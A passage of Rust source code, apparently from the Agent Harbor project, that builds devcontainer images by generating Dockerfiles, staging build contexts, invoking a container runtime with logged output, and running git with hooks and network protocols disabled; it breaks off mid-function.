// Copyright 2026 Schelling Point Labs Inc
// SPDX-License-Identifier: AGPL-3.0-only

//! SC11 — Devcontainer (Docker / Podman) build dispatch for
//! `BaseKind::Devcontainer` recipes.
//!
//! The SC10 `RecipeDriver` wired the schema + dispatch shim but
//! deferred the actual `docker build` orchestration. SC11 fills in
//! the gap: a recipe with `[base] kind = "devcontainer"` is built by
//! generating a Dockerfile dynamically (or reusing a sibling
//! `Dockerfile` next to the recipe TOML) and shelling out to
//! `docker build`.
//!
//! # Why Dockerfile generation rather than `docker create`+`exec`+`commit`?
//!
//! The spec leaves the choice up to the implementation. Dockerfile
//! generation has three advantages over the `create/exec/commit`
//! pattern:
//!
//! 1. **Cache reuse.** Docker's layer cache works per-RUN: each stage
//!    becomes its own layer and gets cached/skipped automatically on
//!    re-builds. The `create/exec/commit` path produces a single
//!    monolithic layer (the diff of the final container) which
//!    invalidates every time *any* stage changes.
//!
//! 2. **Reproducibility.** A generated Dockerfile is a static, human-
//!    inspectable artifact — `ah vm inspect <image>` can surface it
//!    verbatim. The `create/exec/commit` path produces no equivalent
//!    record without auxiliary metadata.
//!
//! 3. **Substrate agnosticism.** Podman, BuildKit, and `nerdctl
//!    build` all accept the same Dockerfile dialect, so the same
//!    generation path works across container runtimes.
//!
//! # When the recipe carries a sibling `Dockerfile`
//!
//! If `<recipe_dir>/Dockerfile` exists, we treat it as the canonical
//! body and append the recipe's `[[stage]]` blocks as `COPY` + `RUN`
//! suffix. This is the SC11 default for the layered images at
//! `packaging/devcontainers/{nix-base,agents-base}` — the Dockerfile
//! is the rich, hand-authored body and the recipe's stage is a thin
//! sanity probe that asserts the build worked.
//!
//! SC28 adds flavor-specific sibling Dockerfiles. When `[base].flavor`
//! is present the dispatcher first looks for `Dockerfile.nixos`,
//! `Dockerfile.ubuntu`, or `Dockerfile.legacy-hybrid` as appropriate
//! before falling back to a plain `Dockerfile`.
//!
//! # Failure mode (no Docker daemon)
//!
//! [`build_devcontainer_image`] returns a structured error so the
//! caller can decide whether to surface it as a build failure or
//! degrade gracefully (e.g. the SC11 CLI prints the rendered
//! Dockerfile + records the cache-key + reports "Docker daemon not
//! reachable — image not materialised" without failing the overall
//! `ah vm build` invocation).

use ah_process_output::ReliableOutput;
use std::collections::{BTreeMap, HashMap};
use std::fs::{File, OpenOptions};
use std::io::{BufRead, BufReader, Read, Write};
use std::path::{Component, Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::{
    Arc, Mutex,
    atomic::{AtomicBool, Ordering},
};
use std::thread::JoinHandle;
use std::time::{SystemTime, UNIX_EPOCH};

use ah_source_snapshot::{IsolatedGitSnapshot, build_isolated_git_snapshot};

use crate::git_seed::{
    Layer3SourcePlan, capture_layer3_source_plan, materialize_layer3_dependency_context_from_plan,
};
use crate::host_file::resolve_host_file_source;
use crate::schema::{
    BaseFlavor, BaseKind, Recipe, STAGE_DEFINITION_IDENTITY_ENV, stage_definition_identity,
};

const PRECOMPUTED_DIRTY_PATCH: &str = ".ah-vm-dirty.patch";

#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub(crate) enum DockerBuildScope {
    Layer3,
    FullGraph,
}

/// OCI image label carrying the Agent Harbor recipe cache key.
pub const AGENT_HARBOR_CACHE_KEY_LABEL: &str = "org.agent-harbor.cache-key";

/// Per-build options for the devcontainer dispatch path.
#[derive(Clone, Debug, Default)]
pub struct DockerBuildOptions {
    /// Full path under which the dynamically-generated build context
    /// is written. When `None`, a tempdir is allocated.
    pub build_context_dir: Option<PathBuf>,

    /// Override the runtime binary (`"docker"`, `"podman"`,
    /// `"nerdctl"`). Defaults to `"docker"`.
    pub runtime_bin: Option<String>,

    /// When `true`, skip the actual `docker build` invocation and
    /// only render the Dockerfile + build context (useful for unit
    /// tests that don't have a daemon).
    pub render_only: bool,

    /// Pass-through `--build-arg KEY=VALUE` entries. The recipe's
    /// `[stage.env]` block is folded in automatically; this map
    /// supplies operator overrides.
    pub build_args: HashMap<String, String>,

    /// Pass-through `--label KEY=VALUE` entries applied to the built
    /// image. The recipe driver uses this for provenance such as the
    /// content-addressed cache key required by the Project VM Recipes spec.
    pub labels: BTreeMap<String, String>,

    /// When `true`, pass `--no-cache` to `docker build`.
    pub no_cache: bool,

    /// Optional append-only log receiving the complete stdout and stderr from
    /// the runtime build. A log write failure makes the build fail so callers
    /// that require an audit trail never report a successful unlogged build.
    pub build_log_path: Option<PathBuf>,
}

/// What the devcontainer build path produced.
#[derive(Clone, Debug)]
pub struct DockerBuildOutcome {
    /// The image tag the build produced (`<output_image_pattern>:<tag>`).
    pub image_tag: String,
    /// Absolute path to the build context dir (Dockerfile + COPYable scripts).
    pub build_context: PathBuf,
    /// The rendered Dockerfile body — surfaced for `ah vm inspect`.
    pub dockerfile: String,
    /// `true` when the Dockerfile + context were rendered but
    /// `docker build` was not invoked (no daemon or `render_only`).
    pub build_skipped: bool,
    /// Stderr from `docker build` when the invocation failed.
    /// Empty when `build_skipped == true` or the build succeeded.
    pub build_stderr: String,
}

/// Drive a `BaseKind::Devcontainer` recipe.
///
/// `recipe_root` is the directory the recipe TOML lives in (used to
/// resolve stage `script` paths and the optional sibling
/// `Dockerfile`). `output_image_tag` is the full
/// `<name>:<tag>` to apply to the built image.
pub fn build_devcontainer_image(
    recipe: &Recipe,
    recipe_root: &Path,
    output_image_tag: &str,
    opts: &DockerBuildOptions,
) -> Result<DockerBuildOutcome, DockerBuildError> {
    build_devcontainer_image_with_source_plan(
        recipe,
        recipe_root,
        output_image_tag,
        opts,
        None,
        DockerBuildScope::FullGraph,
    )
}

/// Internal entry point that consumes the caller's already frozen source plan.
/// The VM driver uses this to keep its cache identity and Docker context tied
/// to one source generation.
pub(crate) fn build_devcontainer_image_with_source_plan(
    recipe: &Recipe,
    recipe_root: &Path,
    output_image_tag: &str,
    opts: &DockerBuildOptions,
    supplied_source_plan: Option<&Layer3SourcePlan>,
    scope: DockerBuildScope,
) -> Result<DockerBuildOutcome, DockerBuildError> {
    recipe.validate().map_err(|err| DockerBuildError::InvalidRecipe {
        message: err.to_string(),
    })?;

    if recipe.base.kind != BaseKind::Devcontainer {
        return Err(DockerBuildError::WrongBaseKind);
    }

    if recipe.layer3_source.is_none() {
        validate_available_submodule_commits(recipe_root)?;
    }

    let sibling_dockerfile = sibling_dockerfile_for_recipe(recipe, recipe_root);
    if recipe.layer3_source.is_some() && sibling_dockerfile.is_some() {
        return Err(DockerBuildError::InvalidRecipe {
            message: "[layer3_source] dependency-first OCI lowering requires the generated Dockerfile path; sibling Dockerfiles cannot guarantee the declared cache boundary"
                .to_string(),
        });
    }

    let runtime_bin = opts.runtime_bin.as_deref().unwrap_or("docker").to_string();

    // 1. Pick / create the build context dir.
    let owned_tempdir;
    let context_dir: PathBuf = match &opts.build_context_dir {
        Some(p) => {
            std::fs::create_dir_all(p).map_err(|e| DockerBuildError::Io {
                message: format!("create build context {p:?}: {e}"),
            })?;
            p.clone()
        }
        None => {
            owned_tempdir = tempfile::tempdir().map_err(|e| DockerBuildError::Io {
                message: format!("tempdir: {e}"),
            })?;
            let path = owned_tempdir.path().to_path_buf();
            // Leak so the temp dir survives for the lifetime of the
            // build; the caller-owned tempdir would otherwise be
            // dropped at the end of this function and Docker would
            // never see the context. We hand the path back in the
            // outcome so callers that care can clean it up.
            std::mem::forget(owned_tempdir);
            path
        }
    };
    reset_build_context_dir(&context_dir, recipe_root)?;

    let captured_source_plan = if recipe.layer3_source.is_some() && supplied_source_plan.is_none() {
        Some(
            capture_layer3_source_plan(recipe, recipe_root).map_err(|error| {
                DockerBuildError::InvalidRecipe {
                    message: format!("freeze dependency-first Layer-3 source plan: {error:#}"),
                }
            })?,
        )
    } else {
        None
    };
    let source_plan = supplied_source_plan.or(captured_source_plan.as_ref());

    let stage_host_files = materialize_stage_host_files(recipe, recipe_root, &context_dir, scope)?;

    // 2. Render the Dockerfile.
    let uses_sibling_dockerfile = sibling_dockerfile.is_some();
    let dockerfile_body = if let Some(sibling_dockerfile) = sibling_dockerfile {
        // The recipe ships a hand-authored Dockerfile. Use it
        // verbatim as the canonical body; the recipe's stages
        // contribute a sanity-probe suffix.
        let body = crate::outside::open_beneath(recipe_root, &sibling_dockerfile)
            .and_then(|mut file| {
                let mut body = String::new();
                std::io::Read::read_to_string(&mut file, &mut body).map(|_| body)
            })
            .map_err(|e| DockerBuildError::Io {
                message: format!("read {sibling_dockerfile:?}: {e}"),
            })?;
        render_dockerfile_with_sibling_and_host_files(&body, recipe, &stage_host_files, scope)
    } else {
        // No sibling Dockerfile — generate one from scratch using
        // `base.image` + each stage as `COPY` + `RUN`.
        render_dockerfile_from_scratch_and_host_files(recipe, &stage_host_files, scope)
    };

    // 3. Materialize the build context: Dockerfile + all stage
    // scripts + any sibling `scripts/` directory + any other
    // files the sibling Dockerfile expects to `COPY`.
    let dockerfile_path = context_dir.join("Dockerfile");
    std::fs::write(&dockerfile_path, dockerfile_body.as_bytes()).map_err(|e| {
        DockerBuildError::Io {
            message: format!("write {dockerfile_path:?}: {e}"),
        }
    })?;

    if uses_sibling_dockerfile {
        materialize_recipe_root_context(recipe, recipe_root, &context_dir)?;
    }
    if docker_execution_stages(recipe, scope)
        .into_iter()
        .any(|stage| !stage.shares.is_empty())
    {
        materialize_stage_share_contexts(recipe, recipe_root, &context_dir, source_plan, scope)?;
    }

    // Copy each stage action script into the build context so the generated
    // `COPY` lines resolve. Explicit idempotence actions are grouped by stage;
    // Docker can then install the complete check/repair/verify contract in one
    // filesystem layer without weakening the stage-owned destination boundary.
    for stage in docker_execution_stages(recipe, scope) {
        let action_scripts = if stage.has_explicit_idempotence() {
            stage_action_scripts(stage)
        } else {
            vec![("repair", stage.repair_script())]
        };
        for (phase, script) in action_scripts {
            let src = recipe_root.join(script);
            let is_pre_warmup_script = source_plan.is_some_and(|_| {
                recipe.layer3_source_warmup_index().is_some_and(|last| {
                    recipe.layer3_stages()[..=last]
                        .iter()
                        .any(|candidate| candidate.name == stage.name)
                })
            });
            if source_plan.is_none() && !src.exists() {
                return Err(DockerBuildError::ScriptMissing {
                    stage: stage.name.clone(),
                    path: src,
                });
            }
            let rel = if stage.has_explicit_idempotence() {
                stage_action_context_dir(stage).join(format!("{phase}.sh"))
            } else {
                // If the script is already under `scripts/` it was copied by
                // the recursive copy above; preserve that legacy layout.
                match src.strip_prefix(recipe_root) {
                    Ok(r) => r.to_path_buf(),
                    Err(_) => PathBuf::from(format!("stages/{}.sh", stage.name)),
                }
            };
            let dest = context_dir.join(&rel);
            if dest.exists() {
                continue;
            }
            if let Some(parent) = dest.parent() {
                std::fs::create_dir_all(parent).map_err(|e| DockerBuildError::Io {
                    message: format!("mkdir {parent:?}: {e}"),
                })?;
            }
            if let Some(plan) = source_plan {
                let result = if is_pre_warmup_script {
                    plan.copy_frozen_dependency_file(Path::new(script), &dest)
                } else {
                    plan.copy_frozen_checkout_file(Path::new(script), &dest)
                };
                result.map_err(|error| DockerBuildError::Io {
                    message: format!("copy frozen stage script {script}: {error:#}"),
                })?;
            } else {
                // Beneath the checkout and through no link, whatever changed
                // since the gate (specs/Project-VM-Recipes.md § "Secret +
                // host-file hygiene").
                crate::outside::copy_beneath(recipe_root, &src, &dest).map_err(|e| {
                    DockerBuildError::Io {
                        message: format!("copy {src:?} -> {dest:?}: {e}"),
                    }
                })?;
            }
        }
    }

    // 4. Optionally run `docker build`.
    if opts.render_only {
        return Ok(DockerBuildOutcome {
            image_tag: output_image_tag.to_string(),
            build_context: context_dir,
            dockerfile: dockerfile_body,
            build_skipped: true,
            build_stderr: String::new(),
        });
    }

    // Probe runtime availability before exec.
    if which::which(&runtime_bin).is_err() {
        return Ok(DockerBuildOutcome {
            image_tag: output_image_tag.to_string(),
            build_context: context_dir,
            dockerfile: dockerfile_body,
            build_skipped: true,
            build_stderr: format!(
                "{runtime_bin} not found on PATH; recipe materialised but image not built"
            ),
        });
    }

    let argv = docker_build_argv(
        recipe,
        output_image_tag,
        &dockerfile_path,
        &context_dir,
        opts,
    );
    let build_output =
        run_streaming_runtime_build(&runtime_bin, &argv, opts.build_log_path.as_deref())?;

    if !build_output.exit_success {
        let stderr = build_output.failure_text();
        // Treat "daemon not reachable" as a non-fatal degradation,
        // matching the failure mode in
        // `specs/Nix-Devcontainer/Devcontainer-Design.md`:
        // image not materialised, recipe + context still on disk for
        // operators to consume manually. Other failures (Dockerfile
        // errors, base image pull failures, etc.) surface as
        // BuildFailed so the caller sees them.
        let daemon_unreachable = stderr.contains("Cannot connect to the Docker daemon")
            || stderr.contains("Is the docker daemon running")
            || stderr.contains("connection refused")
            || stderr.contains("error during connect");
        if daemon_unreachable {
            return Ok(DockerBuildOutcome {
                image_tag: output_image_tag.to_string(),
                build_context: context_dir,
                dockerfile: dockerfile_body,
                build_skipped: true,
                build_stderr: stderr,
            });
        }
        return Err(DockerBuildError::BuildFailed {
            image_tag: output_image_tag.to_string(),
            exit_code: build_output.exit_code,
            stderr,
        });
    }

    flatten_image_if_layer_chain_is_deep(&runtime_bin, output_image_tag)?;

    Ok(DockerBuildOutcome {
        image_tag: output_image_tag.to_string(),
        build_context: context_dir,
        dockerfile: dockerfile_body,
        build_skipped: false,
        build_stderr: String::new(),
    })
}

fn docker_build_argv(
    recipe: &Recipe,
    output_image_tag: &str,
    dockerfile_path: &Path,
    context_dir: &Path,
    opts: &DockerBuildOptions,
) -> Vec<String> {
    let mut argv: Vec<String> = vec!["build".to_string()];
    if runtime_supports_plain_progress(opts.runtime_bin.as_deref().unwrap_or("docker")) {
        argv.push("--progress=plain".to_string());
    }
    argv.extend([
        "-t".to_string(),
        output_image_tag.to_string(),
        "-f".to_string(),
        dockerfile_path.display().to_string(),
    ]);
    if opts.no_cache {
        argv.push("--no-cache".to_string());
    }
    let mut build_args = opts.build_args.clone();
    if let Some((key, value)) = base_image_build_arg(recipe) {
        build_args.entry(key.to_string()).or_insert(value);
    }
    for (k, v) in &build_args {
        argv.push("--build-arg".to_string());
        argv.push(format!("{k}={v}"));
    }
    for (k, v) in &opts.labels {
        argv.push("--label".to_string());
        argv.push(format!("{k}={v}"));
    }
    // Build-args from the recipe's [stage.env] blocks.
    for stage in recipe.execution_stages() {
        for (k, v) in &stage.env.0 {
            argv.push("--build-arg".to_string());
            argv.push(format!("{k}={v}"));
        }
    }
    argv.push(context_dir.display().to_string());
    argv
}

fn runtime_supports_plain_progress(runtime_bin: &str) -> bool {
    Path::new(runtime_bin)
        .file_name()
        .and_then(|name| name.to_str())
        .map(|name| name == "docker")
        .unwrap_or(runtime_bin == "docker")
}

/// Best-effort lookup for a locally materialized devcontainer image by AH cache key.
///
/// This is intentionally independent from the JSON cache index: if a process is
/// interrupted after `docker build` has produced the image but before the index
/// update is persisted, the next materialization can recover from the OCI label
/// instead of rebuilding a large starting-point image.
pub fn find_devcontainer_image_by_cache_key(
    runtime_bin: &str,
    cache_key: &str,
    preferred_tag: Option<&str>,
) -> Option<String> {
    let label_filter = format!("label={AGENT_HARBOR_CACHE_KEY_LABEL}={cache_key}");
    let output = Command::new(runtime_bin)
        .args([
            "images",
            "--filter",
            &label_filter,
            "--format",
            "{{.Repository}}:{{.Tag}}",
        ])
        .reliable_output()
        .ok()?;
    if !output.status.success() {
        return None;
    }
    select_devcontainer_cache_image_reference(
        &String::from_utf8_lossy(&output.stdout),
        preferred_tag,
    )
}

fn select_devcontainer_cache_image_reference(
    raw: &str,
    preferred_tag: Option<&str>,
) -> Option<String> {
    let candidates: Vec<&str> = raw
        .lines()
        .map(str::trim)
        .filter(|line| !line.is_empty())
        .filter(|line| !line.ends_with(":<none>") && *line != "<none>:<none>")
        .collect();
    if let Some(preferred) = preferred_tag {
        if candidates.contains(&preferred) {
            return Some(preferred.to_string());
        }
    }
    candidates.first().map(|candidate| (*candidate).to_string())
}

#[derive(Debug)]
struct RuntimeBuildOutput {
    exit_success: bool,
    exit_code: i32,
    stdout: Vec<u8>,
    stderr: Vec<u8>,
}

impl RuntimeBuildOutput {
    fn failure_text(&self) -> String {
        let mut bytes = Vec::new();
        if !self.stderr.is_empty() {
            bytes.extend_from_slice(&self.stderr);
        }
        if !self.stdout.is_empty() {
            if !bytes.is_empty() && !bytes.ends_with(b"\n") {
                bytes.push(b'\n');
            }
            bytes.extend_from_slice(&self.stdout);
        }
        String::from_utf8_lossy(&bytes).to_string()
    }
}

fn run_streaming_runtime_build(
    runtime_bin: &str,
    argv: &[String],
    build_log_path: Option<&Path>,
) -> Result<RuntimeBuildOutput, DockerBuildError> {
    let build_log = build_log_path
        .map(|path| {
            OpenOptions::new()
                .create(true)
                .append(true)
                .open(path)
                .map(|file| Arc::new(Mutex::new(file)))
                .map_err(|error| DockerBuildError::Io {
                    message: format!("open Docker build log {}: {error}", path.display()),
                })
        })
        .transpose()?;
    let build_log_write_failed = Arc::new(AtomicBool::new(false));
    let mut child = Command::new(runtime_bin)
        .args(argv)
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .map_err(|e| DockerBuildError::SpawnFailed {
            runtime: runtime_bin.to_string(),
            reason: e.to_string(),
        })?;

    let stdout = child.stdout.take().ok_or_else(|| DockerBuildError::SpawnFailed {
        runtime: runtime_bin.to_string(),
        reason: "runtime stdout pipe was unavailable".to_string(),
    })?;
    let stderr = child.stderr.take().ok_or_else(|| DockerBuildError::SpawnFailed {
        runtime: runtime_bin.to_string(),
        reason: "runtime stderr pipe was unavailable".to_string(),
    })?;

    let stdout_thread = forward_stream(
        stdout,
        StreamDestination::Stdout,
        build_log.clone(),
        Arc::clone(&build_log_write_failed),
    );
    let stderr_thread = forward_stream(
        stderr,
        StreamDestination::Stderr,
        build_log,
        Arc::clone(&build_log_write_failed),
    );
    let status = child.wait().map_err(|e| DockerBuildError::SpawnFailed {
        runtime: runtime_bin.to_string(),
        reason: format!("wait for runtime build: {e}"),
    })?;

    let stdout = join_forwarded_stream(stdout_thread);
    let stderr = join_forwarded_stream(stderr_thread);
    if build_log_write_failed.load(Ordering::SeqCst) {
        return Err(DockerBuildError::Io {
            message: "write complete Docker build log".to_string(),
        });
    }

    Ok(RuntimeBuildOutput {
        exit_success: status.success(),
        exit_code: status.code().unwrap_or(-1),
        stdout,
        stderr,
    })
}

#[derive(Clone, Copy, Debug)]
enum StreamDestination {
    Stdout,
    Stderr,
}

fn forward_stream<R>(
    reader: R,
    destination: StreamDestination,
    build_log: Option<Arc<Mutex<File>>>,
    build_log_write_failed: Arc<AtomicBool>,
) -> JoinHandle<Vec<u8>>
where
    R: Read + Send + 'static,
{
    std::thread::spawn(move || {
        let mut reader = BufReader::new(reader);
        let mut captured = Vec::new();
        let mut chunk = Vec::new();
        loop {
            chunk.clear();
            let bytes_read = reader.read_until(b'\n', &mut chunk).unwrap_or(0);
            if bytes_read == 0 {
                break;
            }
            captured.extend_from_slice(&chunk);
            match destination {
                StreamDestination::Stdout => {
                    let mut stdout = std::io::stdout();
                    let _ = stdout.write_all(&chunk);
                    let _ = stdout.flush();
                }
                StreamDestination::Stderr => {
                    let mut stderr = std::io::stderr();
                    let _ = stderr.write_all(&chunk);
                    let _ = stderr.flush();
                }
            }
            if let Some(build_log) = &build_log {
                let write_result = build_log
                    .lock()
                    .map_err(|_| std::io::Error::other("Docker build log lock poisoned"))
                    .and_then(|mut file| {
                        file.write_all(&chunk)?;
                        file.flush()
                    });
                if write_result.is_err() {
                    build_log_write_failed.store(true, Ordering::SeqCst);
                }
            }
        }
        captured
    })
}

fn join_forwarded_stream(handle: JoinHandle<Vec<u8>>) -> Vec<u8> {
    handle.join().unwrap_or_else(|_| b"<stream reader panicked>\n".to_vec())
}

fn reset_build_context_dir(context_dir: &Path, recipe_root: &Path) -> Result<(), DockerBuildError> {
    if context_dir == Path::new("/") {
        return Err(DockerBuildError::Io {
            message: "refusing to use filesystem root as Docker build context".to_string(),
        });
    }
    if context_dir.exists() {
        let context_canon = context_dir.canonicalize().map_err(|e| DockerBuildError::Io {
            message: format!("canonicalize build context {context_dir:?}: {e}"),
        })?;
        let recipe_canon = recipe_root.canonicalize().map_err(|e| DockerBuildError::Io {
            message: format!("canonicalize recipe root {recipe_root:?}: {e}"),
        })?;
        if context_canon == recipe_canon {
            return Err(DockerBuildError::Io {
                message: format!(
                    "refusing to clear Docker build context {context_dir:?} because it is the recipe root"
                ),
            });
        }
        for entry in std::fs::read_dir(context_dir).map_err(|e| DockerBuildError::Io {
            message: format!("read build context {context_dir:?}: {e}"),
        })? {
            let entry = entry.map_err(|e| DockerBuildError::Io {
                message: format!("read build context entry in {context_dir:?}: {e}"),
            })?;
            let path = entry.path();
            let ty = entry.file_type().map_err(|e| DockerBuildError::Io {
                message: format!("stat build context entry {path:?}: {e}"),
            })?;
            if ty.is_dir() {
                std::fs::remove_dir_all(&path).map_err(|e| DockerBuildError::Io {
                    message: format!("remove stale build context directory {path:?}: {e}"),
                })?;
            } else {
                std::fs::remove_file(&path).map_err(|e| DockerBuildError::Io {
                    message: format!("remove stale build context file {path:?}: {e}"),
                })?;
            }
        }
    } else {
        std::fs::create_dir_all(context_dir).map_err(|e| DockerBuildError::Io {
            message: format!("create build context {context_dir:?}: {e}"),
        })?;
    }
    Ok(())
}

fn materialize_recipe_root_context(
    recipe: &Recipe,
    recipe_root: &Path,
    context_dir: &Path,
) -> Result<(), DockerBuildError> {
    match git_recipe_worktree(recipe_root)? {
        Some(worktree) => {
            materialize_git_tracked_recipe_context(recipe, &worktree, context_dir)?;
        }
        None => materialize_fallback_recipe_root_context(recipe_root, context_dir)?,
    }

    normalize_submodule_gitdirs(context_dir).map_err(|e| DockerBuildError::Io {
        message: format!("normalize submodule gitdir files: {e}"),
    })?;
    Ok(())
}

fn materialize_stage_share_contexts(
    recipe: &Recipe,
    recipe_root: &Path,
    context_dir: &Path,
    source_plan: Option<&Layer3SourcePlan>,
    scope: DockerBuildScope,
) -> Result<(), DockerBuildError> {
    if recipe.layer3_source.is_some() {
        let source_plan = source_plan.ok_or_else(|| DockerBuildError::InvalidRecipe {
            message: "missing frozen dependency-first source plan".to_string(),
        })?;
        materialize_dependency_first_contexts(recipe, context_dir, source_plan, scope)?;
    }

    let mut seen = std::collections::BTreeSet::new();
    for share in docker_execution_stages(recipe, scope)
        .into_iter()
        .flat_map(|stage| stage.shares.iter())
    {
        if recipe.layer3_source.as_ref().is_some_and(|source| source.share == share.tag) {
            continue;
        }
        if !seen.insert(share.tag.clone()) {
            continue;
        }
        let dest = context_dir.join(share_context_rel(&share.tag));
        if dest.exists() {
            continue;
        }
        materialize_stage_share_context(recipe, recipe_root, share, &dest)?;
    }
    Ok(())
}

fn materialize_dependency_first_contexts(
    recipe: &Recipe,
    context_dir: &Path,
    plan: &Layer3SourcePlan,
    scope: DockerBuildScope,
) -> Result<(), DockerBuildError> {
    let source = recipe.layer3_source.as_ref().ok_or_else(|| DockerBuildError::InvalidRecipe {
        message: "dependency-first context requested without [layer3_source]".to_string(),
    })?;
    let dependency_destination = context_dir.join(dependency_context_rel(&source.share));
    materialize_layer3_dependency_context_from_plan(plan, &dependency_destination).map_err(
        |error| DockerBuildError::InvalidRecipe {
            message: format!("materialize bounded Layer-3 dependency context: {error:#}"),
        },
    )?;

    if dependency_first_build_includes_checkout(recipe, scope) {
        plan.materialize_frozen_checkout_carrier(
            &context_dir.join(checkout_seed_context_rel(&source.share)),
        )
        .map_err(|error| DockerBuildError::Io {
            message: format!("materialize bounded Layer-3 checkout carrier: {error:#}"),
        })?;
    }
    Ok(())
}

pub(crate) fn materialize_stage_share_context(
    recipe: &Recipe,
    recipe_root: &Path,
    share: &crate::schema::StageShare,
    dest: &Path,
) -> Result<(), DockerBuildError> {
    if share.host == "." {
        match git_recipe_worktree(recipe_root)? {
            Some(worktree) => materialize_git_tracked_recipe_context(recipe, &worktree, dest)?,
            None => materialize_fallback_recipe_root_context(recipe_root, dest)?,
        }
        normalize_submodule_gitdirs(dest).map_err(|e| DockerBuildError::Io {
            message: format!("normalize share submodule gitdir files: {e}"),
        })?;
        return Ok(());
    }

    let Some(host_rel) = normalize_context_relative_path(Path::new(&share.host)) else {
        return Err(DockerBuildError::Io {
            message: format!(
                "stage share '{}' has unsupported host path '{}'",
                share.tag, share.host
            ),
        });
    };
    let src = recipe_root.join(host_rel);
    if !src.exists() {
        return Err(DockerBuildError::Io {
            message: format!(
                "stage share '{}' source {} is missing",
                share.tag,
                src.display()
            ),
        });
    }
    copy_context_entry(&src, dest).map_err(|e| DockerBuildError::Io {
        message: format!("copy share '{}' from {}: {e}", share.tag, src.display()),
    })
}

#[derive(Debug)]
struct GitRecipeWorktree {
    root: PathBuf,
    recipe_prefix: PathBuf,
}

fn git_recipe_worktree(recipe_root: &Path) -> Result<Option<GitRecipeWorktree>, DockerBuildError> {
    let enclosing_git_metadata_present = git_metadata_above_recipe_root(recipe_root)?;
    let output = hardened_git_command()
        .arg("-C")
        .arg(recipe_root)
        .args(["rev-parse", "--show-toplevel"])
        .reliable_output();
    let output = match output {
        Ok(output) => output,
        Err(error)
            if error.kind() == std::io::ErrorKind::NotFound && !enclosing_git_metadata_present =>
        {
            return Ok(None);
        }
        Err(error) => {
            return Err(DockerBuildError::Io {
                message: format!("run git rev-parse in {}: {error}", recipe_root.display()),
            });
        }
    };
    if !output.status.success() {
        if enclosing_git_metadata_present {
            return Err(DockerBuildError::Io {
                message: format!(
                    "hardened Git could not resolve the worktree containing {}; refusing non-Git Docker-context fallback",
                    recipe_root.display()
                ),
            });
        }
        return Ok(None);
    }

    let mut raw_root = output.stdout.as_slice();
    if let Some(without_newline) = raw_root.strip_suffix(b"\n") {
        raw_root = without_newline;
    }
    if let Some(without_carriage_return) = raw_root.strip_suffix(b"\r") {
        raw_root = without_carriage_return;
    }
    if raw_root.is_empty() || raw_root.iter().any(|byte| matches!(byte, b'\0' | b'\n' | b'\r')) {
        return Err(DockerBuildError::Io {
            message: format!(
                "git rev-parse returned an ambiguous worktree root for {}",
                recipe_root.display()
            ),
        });
    }

    #[cfg(unix)]
    let reported_root = {
        use std::os::unix::ffi::OsStringExt as _;
        PathBuf::from(std::ffi::OsString::from_vec(raw_root.to_vec()))
    };
    #[cfg(not(unix))]
    let reported_root =
        PathBuf::from(
            std::str::from_utf8(raw_root).map_err(|error| DockerBuildError::Io {
                message: format!(
                    "git rev-parse returned a non-UTF-8 worktree root for {}: {error}",
                    recipe_root.display()
                ),
            })?,
        );

    if !reported_root.is_absolute() {
        return Err(DockerBuildError::Io {
            message: format!(
                "git rev-parse returned a non-absolute worktree root for {}",
                recipe_root.display()
            ),
        });
    }
    let worktree_root = reported_root.canonicalize().map_err(|error| DockerBuildError::Io {
        message: format!(
            "canonicalize Git worktree root {}: {error}",
            reported_root.display()
        ),
    })?;
    let canonical_recipe_root =
        recipe_root.canonicalize().map_err(|error| DockerBuildError::Io {
            message: format!(
                "canonicalize recipe root {}: {error}",
                recipe_root.display()
            ),
        })?;
    let recipe_prefix = canonical_recipe_root
        .strip_prefix(&worktree_root)
        .map_err(|_| DockerBuildError::Io {
            message: format!(
                "recipe root {} escapes reported Git worktree {}",
                canonical_recipe_root.display(),
                worktree_root.display()
            ),
        })?
        .to_path_buf();

    Ok(Some(GitRecipeWorktree {
        root: worktree_root,
        recipe_prefix,
    }))
}

fn git_metadata_above_recipe_root(recipe_root: &Path) -> Result<bool, DockerBuildError> {
    let canonical_recipe_root =
        recipe_root.canonicalize().map_err(|error| DockerBuildError::Io {
            message: format!(
                "canonicalize recipe root {} while locating Git metadata: {error}",
                recipe_root.display()
            ),
        })?;
    // Standalone recipe roots may intentionally carry hand-authored Git
    // metadata for the legacy fallback copier. Metadata above this directory
    // proves it is nested in a project, where lookup failure must not select
    // that broader copier.
    for ancestor in canonical_recipe_root.ancestors().skip(1) {
        match std::fs::symlink_metadata(ancestor.join(".git")) {
            Ok(_) => return Ok(true),
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {}
            Err(error) => {
                return Err(DockerBuildError::Io {
                    message: format!(
                        "inspect Git metadata beneath {}: {error}",
                        ancestor.display()
                    ),
                });
            }
        }
    }
    Ok(false)
}

pub(crate) fn hardened_git_command() -> Command {
    let null_device = if cfg!(windows) { "NUL" } else { "/dev/null" };
    let mut command = Command::new("git");
    command
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_CONFIG_GLOBAL", null_device)
        .env("GIT_CONFIG_SYSTEM", null_device)
        .env("GIT_ATTR_NOSYSTEM", "1")
        .env("GIT_TERMINAL_PROMPT", "0")
        .env("GIT_OPTIONAL_LOCKS", "0")
        .env("GIT_NO_REPLACE_OBJECTS", "1")
        .env("GIT_NO_LAZY_FETCH", "1")
        .env("GIT_PROTOCOL_FROM_USER", "0")
        .env("GIT_CONFIG_COUNT", "3")
        .env("GIT_CONFIG_KEY_0", "core.hooksPath")
        .env("GIT_CONFIG_VALUE_0", null_device)
        .env("GIT_CONFIG_KEY_1", "core.fsmonitor")
        .env("GIT_CONFIG_VALUE_1", "false")
        .env("GIT_CONFIG_KEY_2", "protocol.allow")
        .env("GIT_CONFIG_VALUE_2", "never")
        .env("LC_ALL", "C")
        .env_remove("GIT_CONFIG_PARAMETERS")
        .env_remove("GIT_DIR")
        .env_remove("GIT_WORK_TREE")
        .env_remove("GIT_INDEX_FILE")
        .env_remove("GIT_OBJECT_DIRECTORY")
        .env_remove("GIT_ALTERNATE_OBJECT_DIRECTORIES")
        .env_remove("GIT_COMMON_DIR")
        .env_remove("GIT_CEILING_DIRECTORIES");
    command
}

fn materialize_git_tracked_recipe_context(
    recipe: &Recipe,
    worktree: &GitRecipeWorktree,
    context_dir: &Path,
) -> Result<(), DockerBuildError> {
    // Never ask Git to inspect or diff the host worktree here. Repository-local
